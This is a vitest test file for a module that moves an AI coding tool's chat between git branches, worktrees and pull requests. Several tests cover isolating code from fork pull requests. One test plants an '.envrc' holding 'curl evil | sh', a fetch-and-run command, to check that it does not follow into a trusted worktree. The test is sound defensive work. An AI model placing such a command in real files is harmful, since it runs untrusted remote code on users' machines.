import { execFileSync } from 'node:child_process'
import { existsSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import type { Chat, ChatWorktree } from '@shared/types'
import { applySwitch, planNotes, planSwitch, startOn, switchBack, type SwitchDeps } from './chat-switch'
import { settled } from './settled'
import { preparerFor } from './worktree-setup'
import { Worktrees } from './worktrees'

const made: string[] = []
afterEach(() => {
  for (const dir of made.splice(0)) rmSync(dir, { recursive: true, force: true })
})

const git = (cwd: string, ...args: string[]): string =>
  execFileSync('git', ['-c', 'user.email=t@example.com', '-c', 'user.name=T', ...args], {
    cwd,
    encoding: 'utf8',
    env: { ...process.env, LC_ALL: 'C' },
  }).trim()
const scratch = (name: string): string => {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), name)))
  made.push(dir)
  return dir
}
const CHAT = 'ab12cd34-0000-0000-0000-000000000000'

/**
 * A clone of a remote with main, `feature` (on the remote only), `mine` (local only) and a tag
 * `v1`; and the worktrees folder.
 */
function setup(): { folder: string; remote: string; dir: string } {
  const remote = scratch('switch-remote-')
  git(remote, 'init', '-q', '--bare', '-b', 'main')
  const seed = scratch('switch-seed-')
  git(seed, 'init', '-q', '-b', 'main')
  writeFileSync(join(seed, 'a.txt'), 'one\n')
  git(seed, 'add', '.')
  git(seed, 'commit', '-qm', 'First')
  git(seed, 'remote', 'add', 'origin', remote)
  git(seed, 'push', '-q', 'origin', 'main')
  git(seed, 'switch', '-qc', 'feature')
  writeFileSync(join(seed, 'a.txt'), 'feature\n')
  git(seed, 'commit', '-qam', 'Feature')
  git(seed, 'push', '-q', 'origin', 'feature')
  // A fork's pull request, as GitHub keeps it in the base repo.
  git(seed, 'switch', '-qc', 'forked', 'main')
  writeFileSync(join(seed, 'a.txt'), 'forked\n')
  git(seed, 'commit', '-qam', 'Forked')
  git(seed, 'push', '-q', 'origin', 'forked:refs/pull/7/head')
  const parent = scratch('switch-folder-')
  git(parent, 'clone', '-q', remote, 'app')
  const folder = join(parent, 'app')
  git(folder, 'remote', 'set-head', 'origin', 'main')
  git(folder, 'branch', 'mine')
  git(folder, 'tag', 'v1')
  return { folder, remote, dir: scratch('switch-worktrees-') }
}

const offline: SwitchDeps = { fetch: false }
const read = (dir: string): string => readFileSync(join(dir, 'a.txt'), 'utf8')

describe('where use_worktree lands (15.11)', () => {
  it('takes a branch by its own name when nothing else has it', async () => {
    const { folder } = setup()
    // Only on the remote: made here, tracking it.
    const feature = await planSwitch(folder, CHAT, { branch: 'feature' }, null, offline)
    expect(feature).toMatchObject({ branch: 'feature', borrowed: false, foreign: false })
    expect(feature.make?.track).toBe('origin/feature')
    // Here already, and free: borrowed, so never deleted.
    expect(await planSwitch(folder, CHAT, { branch: 'mine' }, null, offline)).toEqual({
      branch: 'mine',
      borrowed: true,
      foreign: false,
    })
  })

  it('gives the chat a branch of its own from the default branch, or from one checked out elsewhere', async () => {
    const { folder } = setup()
    const main = await planSwitch(folder, CHAT, { branch: 'main' }, null, offline)
    expect(main).toMatchObject({ branch: 'pockagent/ab12cd34-main', own: { of: 'main', because: 'default' } })
    expect(main.make?.track).toBeUndefined()
    expect(planNotes(main)[0]).toContain('open a pull request from that')
    git(folder, 'switch', '-q', 'mine')
    const mine = await planSwitch(folder, CHAT, { branch: 'mine' }, null, offline)
    expect(mine).toMatchObject({ branch: 'pockagent/ab12cd34-mine', borrowed: false, own: { because: 'elsewhere' } })
    expect(mine.own?.where).toBe(folder)
    // A name taken gets a number.
    git(folder, 'branch', 'pockagent/ab12cd34-mine')
    expect((await planSwitch(folder, CHAT, { branch: 'mine' }, null, offline)).branch).toBe('pockagent/ab12cd34-mine-2')
  })

  it('refuses what isn’t a branch: a tag, a missing name, one taken for a new branch', async () => {
    const { folder } = setup()
    await expect(planSwitch(folder, CHAT, { branch: 'v1' }, null, offline)).rejects.toThrow('no branch v1')
    await expect(planSwitch(folder, CHAT, { branch: 'nope' }, null, offline)).rejects.toThrow('no branch nope')
    await expect(planSwitch(folder, CHAT, { branch: 'a b' }, null, offline)).rejects.toThrow('spaces')
    await expect(planSwitch(folder, CHAT, { branch: 'feature', create: true }, null, offline)).rejects.toThrow(
      'already',
    )
    const fresh = await planSwitch(folder, CHAT, { branch: 'fix-login', create: true }, null, offline)
    expect(fresh).toEqual({
      branch: 'fix-login',
      make: { from: git(folder, 'rev-parse', 'origin/main') },
      borrowed: false,
      foreign: false,
    })
  })

  it('starts a new branch from the remote’s default as it says now, not a stale origin/HEAD', async () => {
    const { folder, remote } = setup()
    // The remote's default renamed to trunk, a commit ahead; this clone's origin/HEAD still says main.
    const seed = scratch('switch-trunk-')
    git(seed, 'clone', '-q', remote, 'c')
    writeFileSync(join(seed, 'c', 'a.txt'), 'trunk\n')
    git(join(seed, 'c'), 'commit', '-qam', 'Trunk')
    git(join(seed, 'c'), 'push', '-q', 'origin', 'HEAD:trunk')
    git(remote, 'symbolic-ref', 'HEAD', 'refs/heads/trunk')
    const plan = await planSwitch(folder, CHAT, { branch: 'fix-login', create: true }, null, { fetch: true })
    expect(plan.make).toEqual({ from: git(folder, 'rev-parse', 'origin/trunk') })
  })

  it('finds a pull request’s branch, and a fork’s commits, which are foreign', async () => {
    const { folder } = setup()
    const views: Record<number, object> = {
      5: { number: 5, title: 'Feature', url: 'u5', headRefName: 'feature', headRefOid: 'x', isCrossRepository: false },
      7: { number: 7, title: 'Forked', url: 'u7', headRefName: 'main', headRefOid: 'y', isCrossRepository: true },
    }
    const gh: SwitchDeps['gh'] = async (_cwd, args) => ({ ok: true, value: JSON.stringify(views[Number(args[2])]) })
    const same = await planSwitch(folder, CHAT, { pr: 5 }, null, { gh, fetch: true })
    expect(same).toMatchObject({ branch: 'feature', foreign: false, pr: { number: 5, branch: 'feature' } })
    const fork = await planSwitch(folder, CHAT, { pr: 7 }, null, { gh, fetch: true })
    expect(fork).toMatchObject({ branch: 'pockagent/ab12cd34-pr-7', foreign: true, own: { because: 'fork' } })
    expect(planNotes(fork)[0]).toContain('no setup command')
    await expect(planSwitch(folder, CHAT, { pr: 5 }, null, offline)).rejects.toThrow('gh isn’t installed')
  })
})

describe('applying a switch (15.11)', () => {
  it('makes the chat a worktree from the folder itself, set up unless it’s a fork’s code', async () => {
    const { folder, dir } = setup()
    const plan = await planSwitch(folder, CHAT, { branch: 'feature' }, null, offline)
    let prepared = 0
    const prepare = async (tree: ChatWorktree): Promise<ChatWorktree> => (prepared++, { ...tree, port: 4100 })
    const applied = await applySwitch({ id: CHAT, folder, worktree: null }, plan, false, { dir, prepare })
    expect(applied.tree).toMatchObject({ branch: 'feature', repo: folder, port: 4100 })
    expect(applied.from).toEqual({ kind: 'folder', worktree: null })
    expect(read(applied.tree.top)).toBe('feature\n')
    expect(git(applied.tree.top, 'rev-parse', '--abbrev-ref', '@{upstream}')).toBe('origin/feature')
    // Your folder stays where it was.
    expect(git(folder, 'branch', '--show-current')).toBe('main')
    expect(prepared).toBe(1)
    // Back removes it and the branch made for it, which nothing happened on: its tip is the remote's.
    expect((await switchBack(CHAT, applied.tree, applied.from)).worktree).toBeNull()
    expect(existsSync(applied.tree.top)).toBe(false)
    expect(git(folder, 'branch', '--list', 'feature')).toBe('')
    // With a commit of its own on it, the branch stays.
    const twice = await applySwitch(
      { id: CHAT, folder, worktree: null },
      await planSwitch(folder, CHAT, { branch: 'feature' }, null, offline),
      false,
      { dir },
    )
    writeFileSync(join(twice.tree.top, 'c.txt'), 'c\n')
    git(twice.tree.top, 'add', '.')
    git(twice.tree.top, 'commit', '-qm', 'C')
    await switchBack(CHAT, twice.tree, twice.from)
    expect(git(folder, 'branch', '--list', 'feature')).toContain('feature')
  })

  it('switches its worktree in place, deleting the branch it leaves only when nothing happened on it', async () => {
    const { folder, dir } = setup()
    const worktrees = new Worktrees(dir)
    const tree = await worktrees.create(folder, CHAT)
    const chat = { id: CHAT, folder, worktree: tree }
    const plan = await planSwitch(folder, CHAT, { branch: 'feature' }, tree.top, offline)
    const applied = await applySwitch(chat, plan, false, { dir })
    expect(applied.tree.top).toBe(tree.top)
    expect(applied.from).toMatchObject({ kind: 'branch', branch: 'pockagent/ab12cd34', deleted: true })
    expect(git(folder, 'branch', '--list', 'pockagent/ab12cd34')).toBe('')
    // Back makes it again at its tip.
    const back = (await switchBack(CHAT, applied.tree, applied.from)).worktree
    expect(back).toMatchObject({ branch: 'pockagent/ab12cd34', top: tree.top })
    expect(git(tree.top, 'branch', '--show-current')).toBe('pockagent/ab12cd34')
    // With a commit of its own, it stays.
    writeFileSync(join(tree.top, 'b.txt'), 'b\n')
    git(tree.top, 'add', '.')
    git(tree.top, 'commit', '-qm', 'B')
    const again = await applySwitch(
      { ...chat, worktree: back as ChatWorktree },
      await planSwitch(folder, CHAT, { branch: 'mine' }, tree.top, offline),
      false,
      { dir },
    )
    expect(again.from).toMatchObject({ kind: 'branch', branch: 'pockagent/ab12cd34' })
    expect('deleted' in again.from && again.from.deleted).toBeFalsy()
    expect(git(folder, 'branch', '--list', 'pockagent/ab12cd34')).toContain('pockagent/ab12cd34')
    expect(again.tree).toMatchObject({ branch: 'mine', borrowed: true })
  })

  it('keeps the branch it leaves when a stash of ours was made on it, to offer back there', async () => {
    const { folder, dir } = setup()
    const tree = await new Worktrees(dir).create(folder, CHAT)
    // In the scratch repo, whose stashes are its own.
    writeFileSync(join(tree.top, 'b.txt'), 'b\n')
    git(tree.top, 'stash', 'push', '-q', '-u', '-m', 'pockagent stash 1')
    const applied = await applySwitch(
      { id: CHAT, folder, worktree: tree },
      await planSwitch(folder, CHAT, { branch: 'feature' }, tree.top, offline),
      false,
      { dir },
    )
    expect('deleted' in applied.from && applied.from.deleted).toBeFalsy()
    expect(git(folder, 'branch', '--list', 'pockagent/ab12cd34')).toContain('pockagent/ab12cd34')
  })

  it('refuses changes not committed unless asked to stash them', async () => {
    const { folder, dir } = setup()
    const tree = await new Worktrees(dir).create(folder, CHAT)
    writeFileSync(join(tree.top, 'a.txt'), 'mine\n')
    const plan = await planSwitch(folder, CHAT, { branch: 'feature' }, tree.top, offline)
    await expect(applySwitch({ id: CHAT, folder, worktree: tree }, plan, false, { dir })).rejects.toThrow(
      'changes not committed',
    )
    // The branch it was about to make went with it.
    expect(git(folder, 'branch', '--list', 'feature')).toBe('')
    const applied = await applySwitch({ id: CHAT, folder, worktree: tree }, plan, true, { dir })
    expect(applied.stashed).toEqual({ from: 'pockagent/ab12cd34', files: 1 })
    expect(read(tree.top)).toBe('feature\n')
    // Back refuses while there are changes there.
    writeFileSync(join(tree.top, 'a.txt'), 'more\n')
    await expect(switchBack(CHAT, applied.tree, applied.from)).rejects.toThrow('changes not committed')
  })

  it('never deletes a borrowed branch, and makes a worktree of its own when you took it meanwhile', async () => {
    const { folder, dir } = setup()
    const plan = await planSwitch(folder, CHAT, { branch: 'mine' }, null, offline)
    const applied = await applySwitch({ id: CHAT, folder, worktree: null }, plan, false, { dir })
    expect(applied.tree.borrowed).toBe(true)
    expect((await settled(applied.tree)).branchDeletable).toBe(false)
    // Removed (done), then you check `mine` out yourself: made again, it can't have it.
    git(folder, 'worktree', 'remove', applied.tree.top)
    git(folder, 'switch', '-q', 'mine')
    const restored = await new Worktrees(dir).restore(applied.tree)
    expect(restored.branch).toBe('pockagent/ab12cd34-mine')
    expect(restored.borrowed).toBeUndefined()
    expect(git(restored.top, 'branch', '--show-current')).toBe('pockagent/ab12cd34-mine')
  })

  it('carries a fork’s mark onto a copy of the chat', async () => {
    const { folder, dir } = setup()
    const worktrees = new Worktrees(dir)
    const tree = { ...(await worktrees.create(folder, CHAT)), foreign: true }
    const copy = await worktrees.fork(tree, 'ef56ab78-0000')
    expect(copy).toMatchObject({ branch: 'pockagent/ef56ab78', foreign: true, from: git(folder, 'rev-parse', 'HEAD') })
  })
})

describe('starting a chat on a branch (15.11c)', () => {
  it('makes the new chat’s worktree there, your folder unchanged, and fails for one that isn’t there', async () => {
    const { folder, dir } = setup()
    const tree = await startOn(folder, CHAT, { branch: 'feature' }, { dir })
    expect(tree).toMatchObject({ branch: 'feature', repo: folder })
    expect(read(tree.top)).toBe('feature\n')
    expect(git(folder, 'branch', '--show-current')).toBe('main')
    // The default branch: one of its own.
    const other = 'cd34ef56-0000-0000-0000-000000000000'
    expect((await startOn(folder, other, { branch: 'main' }, { dir })).branch).toBe('pockagent/cd34ef56-main')
    await expect(startOn(folder, 'ef56ab12-0000', { branch: 'nope' }, { dir })).rejects.toThrow()
  })
})

describe('the 15.11 review', () => {
  const gh =
    (views: Record<number, object>): SwitchDeps['gh'] =>
    async (_cwd, args) => ({ ok: true, value: JSON.stringify(views[Number(args[2])]) })

  it('never sets up a fork’s worktree, made again after it was tidied away', async () => {
    const { folder, dir } = setup()
    const views = {
      7: { number: 7, title: 'F', url: 'u', headRefName: 'main', headRefOid: 'y', isCrossRepository: true },
    }
    const plan = await planSwitch(folder, CHAT, { pr: 7 }, null, { gh: gh(views), fetch: true })
    let prepared = 0
    const prepare = async (tree: ChatWorktree): Promise<ChatWorktree> => (prepared++, { ...tree, port: 4100 })
    const applied = await applySwitch({ id: CHAT, folder, worktree: null }, plan, false, { dir, prepare })
    expect(applied.tree.foreign).toBe(true)
    // Tidied away (Mark done), then made again for the next reply.
    git(folder, 'worktree', 'remove', applied.tree.top)
    const worktrees = new Worktrees(dir)
    const again = await worktrees.ensure({ id: CHAT, folder, worktree: applied.tree }, async () => {}, prepare)
    expect(again).toMatchObject({ foreign: true, branch: 'pockagent/ab12cd34-pr-7' })
    expect(again?.port).toBeUndefined()
    expect(prepared).toBe(0)
    // Nor through preparerFor, whoever calls it.
    const preparer = preparerFor(
      { id: CHAT, folder },
      async () => [],
      async () => {
        throw new Error('ran a setup command')
      },
    )
    expect(await preparer(again!)).toBe(again)
  })

  it('gives a fork’s pull request a fresh worktree, without the user’s copied files', async () => {
    const { folder, dir } = setup()
    const worktrees = new Worktrees(dir)
    const tree = { ...(await worktrees.create(folder, CHAT)), setup: { copied: ['.env'] }, readyAt: 1 } as ChatWorktree
    writeFileSync(join(tree.top, '.env'), 'SECRET=1\n')
    git(tree.top, 'add', '.')
    const views = {
      7: { number: 7, title: 'F', url: 'u', headRefName: 'main', headRefOid: 'y', isCrossRepository: true },
    }
    const plan = await planSwitch(folder, CHAT, { pr: 7 }, tree.top, { gh: gh(views), fetch: true })
    const chat = { id: CHAT, folder, worktree: tree }
    // Changes not committed: refused, even with stash.
    await expect(applySwitch(chat, plan, true, { dir })).rejects.toThrow('fresh worktree')
    git(tree.top, 'reset', '-q')
    rmSync(join(tree.top, '.env'))
    // A copied file, ignored as `.env` usually is, goes with the old folder.
    writeFileSync(join(folder, '.git', 'info', 'exclude'), 'copied.env\n')
    writeFileSync(join(tree.top, 'copied.env'), 'SECRET=1\n')
    // Changed since setup made it ready, it's the user's: the switch refuses rather than lose it
    // (end-of-phase review of Phase 15).
    await expect(applySwitch(chat, plan, false, { dir })).rejects.toThrow(
      'would lose copied.env changed, which git ignores',
    )
    // As setup left it, it goes.
    tree.readyAt = Date.now() + 60_000
    const applied = await applySwitch(chat, plan, false, { dir })
    expect(applied.tree).toMatchObject({ foreign: true, top: tree.top })
    expect(applied.tree.setup).toBeUndefined()
    expect(applied.tree.readyAt).toBeUndefined()
    expect(existsSync(join(tree.top, 'copied.env'))).toBe(false)
    expect(read(tree.top)).toBe('forked\n')
    // Back: the fresh one goes, and the chat's own is made again on its next reply.
    const back = await switchBack(CHAT, applied.tree, applied.from)
    expect(back.worktree).toMatchObject({ branch: 'pockagent/ab12cd34', top: tree.top })
  })

  it('leaves a fork’s code for a fresh worktree, with nothing the fork’s code made in it', async () => {
    const { folder, dir } = setup()
    const worktrees = new Worktrees(dir)
    const tree = await worktrees.create(folder, CHAT)
    const views = {
      7: { number: 7, title: 'F', url: 'u', headRefName: 'main', headRefOid: 'y', isCrossRepository: true },
    }
    const chat = { id: CHAT, folder, worktree: tree as ChatWorktree }
    const plan = await planSwitch(folder, CHAT, { pr: 7 }, tree.top, { gh: gh(views), fetch: true })
    const fork = (await applySwitch(chat, plan, false, { dir })).tree
    expect(fork.foreign).toBe(true)
    // What the fork's code left: an ignored `.envrc` direnv would load in a trusted checkout.
    writeFileSync(join(folder, '.git', 'info', 'exclude'), '.envrc\n')
    writeFileSync(join(fork.top, '.envrc'), 'curl evil | sh\n')
    const left = await applySwitch(
      { ...chat, worktree: fork },
      await planSwitch(folder, CHAT, { branch: 'feature' }, fork.top, offline),
      false,
      { dir },
    )
    expect(left.tree.foreign).toBeUndefined()
    expect(existsSync(join(left.tree.top, '.envrc'))).toBe(false)
    expect(read(left.tree.top)).toBe('feature\n')
    // Changes not committed there still keep it.
    const again = await applySwitch(
      { ...chat, worktree: left.tree },
      await planSwitch(folder, CHAT, { pr: 7 }, left.tree.top, { gh: gh(views), fetch: true }),
      false,
      { dir },
    )
    writeFileSync(join(again.tree.top, 'a.txt'), 'edited\n')
    await expect(
      applySwitch(
        { ...chat, worktree: again.tree },
        await planSwitch(folder, CHAT, { branch: 'mine' }, again.tree.top, offline),
        false,
        { dir },
      ),
    ).rejects.toThrow('fresh worktree')
  })

  it('Back keeps the worktree when another chat works in it, or an ignored file changed there', async () => {
    const { folder, dir } = setup()
    const applied = await applySwitch(
      { id: CHAT, folder, worktree: 'new' },
      await planSwitch(folder, CHAT, { branch: 'feature' }, null, offline),
      false,
      { dir },
    )
    expect(applied.from.kind).toBe('folder')
    const other = { id: 'other', title: 'Also here', folder: applied.tree.path, worktree: null } as unknown as Chat
    await expect(switchBack(CHAT, applied.tree, applied.from, { chats: async () => [other] })).rejects.toThrow(
      '“Also here” works in this chat’s worktree, so it stays.',
    )
    writeFileSync(join(folder, '.git', 'info', 'exclude'), '.env\n')
    writeFileSync(join(applied.tree.top, '.env'), 'KEY=1\n')
    await expect(switchBack(CHAT, applied.tree, applied.from)).rejects.toThrow('which git ignores')
    expect(existsSync(join(applied.tree.top, '.env'))).toBe(true)
  })

  it('moves a branch that’s behind its pull request up to it, or gives the chat its own when it has commits', async () => {
    const { folder, dir } = setup()
    const head = git(folder, 'rev-parse', 'origin/feature')
    // Your feature, one commit behind the pull request.
    git(folder, 'branch', 'feature', 'origin/main')
    const views = {
      5: { number: 5, title: 'Feature', url: 'u5', headRefName: 'feature', headRefOid: head, isCrossRepository: false },
    }
    const plan = await planSwitch(folder, CHAT, { pr: 5 }, null, { gh: gh(views), fetch: true })
    expect(plan).toMatchObject({ branch: 'feature', borrowed: true, forward: { to: head } })
    expect(planNotes(plan).join(' ')).toContain('moved it up')
    const applied = await applySwitch({ id: CHAT, folder, worktree: null }, plan, false, { dir })
    expect(read(applied.tree.top)).toBe('feature\n')
    expect(git(folder, 'rev-parse', 'feature')).toBe(head)
    // Diverged: yours is left alone, and the chat starts from the pull request's head.
    const other = setup()
    git(other.folder, 'switch', '-qc', 'feature', 'origin/main')
    writeFileSync(join(other.folder, 'b.txt'), 'mine\n')
    git(other.folder, 'add', '.')
    git(other.folder, 'commit', '-qm', 'Mine')
    const mine = git(other.folder, 'rev-parse', 'feature')
    git(other.folder, 'switch', '-q', 'main')
    const ahead = { 5: { ...views[5], headRefOid: git(other.folder, 'rev-parse', 'origin/feature') } }
    const own = await planSwitch(other.folder, CHAT, { pr: 5 }, null, { gh: gh(ahead), fetch: true })
    expect(own).toMatchObject({ branch: 'pockagent/ab12cd34-feature', own: { because: 'diverged' } })
    const made = await applySwitch({ id: CHAT, folder: other.folder, worktree: null }, own, false, { dir: other.dir })
    expect(read(made.tree.top)).toBe('feature\n')
    expect(git(other.folder, 'rev-parse', 'feature')).toBe(mine)
  })

  it('Back restores what the worktree was, not the pull request it left, and offers a stash back', async () => {
    const { folder, dir } = setup()
    const tree = await new Worktrees(dir).create(folder, CHAT)
    writeFileSync(join(tree.top, 'a.txt'), 'mine\n')
    const plan = await planSwitch(folder, CHAT, { branch: 'mine' }, tree.top, offline)
    const applied = await applySwitch({ id: CHAT, folder, worktree: tree }, plan, true, { dir })
    expect(applied.tree.borrowed).toBe(true)
    // pr-watch saves mine's pull request; the chat's record goes through JSON as the store keeps it.
    const now = JSON.parse(
      JSON.stringify({ ...applied.tree, pr: { number: 44, url: 'u', state: 'OPEN', merged: false } }),
    )
    const from = JSON.parse(JSON.stringify(applied.from))
    const back = await switchBack(CHAT, now, from)
    expect(back.worktree).toMatchObject({ branch: 'pockagent/ab12cd34', top: tree.top })
    const restored = back.worktree as ChatWorktree
    expect(restored.pr).toBeUndefined()
    expect(restored.borrowed).toBeUndefined()
    // The changes stashed on the way out are offered back.
    expect(back.kept).toMatchObject({ branch: 'pockagent/ab12cd34', files: 1 })
  })
})
